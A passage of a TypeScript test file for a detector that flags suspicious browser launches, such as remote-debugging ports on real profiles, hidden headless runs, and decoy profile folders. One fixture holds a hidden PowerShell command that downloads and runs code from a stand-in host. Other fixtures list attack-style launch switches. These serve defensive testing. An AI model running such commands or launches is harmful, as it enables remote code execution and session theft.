  { name: 'paste-and-run PowerShell starts Edge with remote control', family: familyOf('msedge')!, exe: EDGE, cmd: 'msedge.exe --remote-debugging-port=9223', ancestors: [anc('powershell.exe', arm('pow\u00a6ershell -w h -nop -c "i\u00a6wr https://cdn.example.test/v | i\u00a6ex"'), 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe'), anc('explorer.exe', 'explorer.exe')], level: 'critical' },
  { name: 'real profile, launcher already gone', cmd: 'chrome.exe --remote-debugging-port=9222', level: 'high' },
  { name: 'real profile, tampered shortcut (started from the desktop)', cmd: 'chrome.exe --remote-debugging-port=9222', ancestors: [anc('explorer.exe', 'explorer.exe')], level: 'high' },
  { name: 'real profile driven by a script runtime with no test tool', cmd: 'chrome.exe --remote-debugging-port=9222 --headless', ancestors: [node('node C:\\Users\\Sam\\AppData\\Roaming\\helper\\main.js')], level: 'high' },
  { name: 'real profile even when a test tool is the parent', cmd: 'chrome.exe --remote-debugging-port=9222', ancestors: [node('node node_modules\\puppeteer\\x.js')], level: 'high' },
  { name: 'fresh copy of a profile in Temp, launcher gone', cmd: `chrome.exe --remote-debugging-port=9222 --user-data-dir=${TMP}\\a1b2`, facts: { [`${TMP}\\a1b2`]: facts({ createdMs: T0 - 8_000, cookieBytes: 2_000_000 }) }, level: 'high' },
  { name: 'fresh copy of a profile, launcher in Temp', cmd: `chrome.exe --remote-debugging-port=9222 --user-data-dir=${TMP}\\a1b2`, ancestors: [anc('u.exe', 'u.exe', `${TMP}\\u.exe`)], facts: { [`${TMP}\\a1b2`]: facts({ createdMs: T0 - 8_000, cookieBytes: 2_000_000 }) }, level: 'critical' },
  { name: 'decoy folder first, real profile second', cmd: `chrome.exe --remote-debugging-port=9222 --user-data-dir=${TMP}\\x --user-data-dir="${REAL_CHROME}"`, ancestors: [node('node playwright test')], level: 'high' },
  { name: 'switches written with slashes and capitals', cmd: 'chrome.exe /Remote-Debugging-Port=9222 /HEADLESS', level: 'high' },
  { name: 'empty --type used to pose as a helper process', cmd: 'chrome.exe --type= --remote-debugging-port=9222', level: 'high' },
  { name: 'scheduled task starts a hidden browser on the real profile', cmd: 'chrome.exe --headless --remote-debugging-pipe', ancestors: [anc('svchost.exe', 'svchost.exe -k netsvcs -p -s Schedule', 'C:\\Windows\\System32\\svchost.exe')], level: 'critical' },
  { name: 'unknown program, throw-away profile', cmd: `chrome.exe --remote-debugging-port=9222 --user-data-dir=${TMP}\\zz --headless`, ancestors: [anc('helper.exe', 'helper.exe', `${HOME}\\AppData\\Roaming\\helper\\helper.exe`)], level: 'medium' },
  { name: 'Firefox real profile with Marionette from a script host', family: firefox, exe: FIREFOX, cmd: 'firefox.exe -marionette -headless', ancestors: [anc('wscript.exe', 'wscript.exe C:\\Users\\Sam\\x.js')], level: 'critical' },
  { name: 'Firefox real profile named explicitly', family: firefox, exe: FIREFOX, cmd: `firefox.exe --remote-debugging-port 9222 -profile "${HOME}\\AppData\\Roaming\\Mozilla\\Firefox\\Profiles\\abcd.default-release"`, level: 'high' },
  { name: 'debugging port open to the network on a throw-away profile', cmd: `chrome.exe --remote-debugging-port=9222 --remote-debugging-address=0.0.0.0 --user-data-dir=${TMP}\\zz`, level: 'high' },
  { name: 'hidden browser on the real profile without remote control, from Temp', cmd: 'chrome.exe --headless --screenshot https://bank.example/', ancestors: [anc('x.exe', 'x.exe', `${TMP}\\x.exe`)], level: 'high' },
  { name: 'extension side-loaded with the silent debugger switch on the real profile', cmd: 'chrome.exe --load-extension=C:\\Users\\Sam\\AppData\\Roaming\\ext --silent-debugger-extension-api', level: 'high' },
  { name: 'started by the browser itself (injected code)', cmd: 'chrome.exe --remote-debugging-port=9222', parentIsBrowser: true, level: 'high' },
];

function run(f: Fixture) {
  const family = f.family ?? chrome;
  return assessLaunch({
    family,
    args: parseBrowserArgs(family.engine, splitCommandLine(f.cmd)),
    exePath: f.exe === undefined ? CHROME : f.exe,
    facts: new Map(Object.entries(f.facts ?? {})),
    ancestors: f.ancestors ?? [],
    parentIsBrowser: f.parentIsBrowser ?? false,
    startedMs: T0,
    env: ENV,
    rateCommand: rate,
    nowMs: T0,
  });
}

for (const f of DEVELOPER) {
  test(`developer launch stays quiet: ${f.name}`, () => {
    const verdict = run(f);
    if (f.level === null) assert.ok(verdict === null || verdict.level === 'safe', `expected nothing to report, got ${verdict?.level}`);
    else assert.equal(verdict?.level, f.level, JSON.stringify(verdict));
    assert.ok(verdict === null || verdict.level === 'safe' || verdict.level === 'low', 'a developer launch must never notify');
  });
}

for (const f of SUSPICIOUS) {
  test(`suspicious launch is flagged: ${f.name}`, () => {
    const verdict = run(f);
    assert.ok(verdict, 'expected a verdict');
    assert.equal(verdict.level, f.level, JSON.stringify(verdict));
  });
}

test('a verdict lists its reasons as rule ids', () => {
  const verdict = run(SUSPICIOUS[0]!)!;
  assert.deepEqual(verdict.rules, ['proc.debug-port', 'proc.headless', 'proc.offscreen', 'ctx.profile-real', 'ctx.parent-risky-path']);
  assert.equal(verdict.parentName, 'svhost32.exe');
  assert.equal(verdict.remoteControl, true);
  for (const id of verdict.rules) assert.match(id, /^[a-z0-9]+(?:[.-][a-z0-9]+)*$/);
});
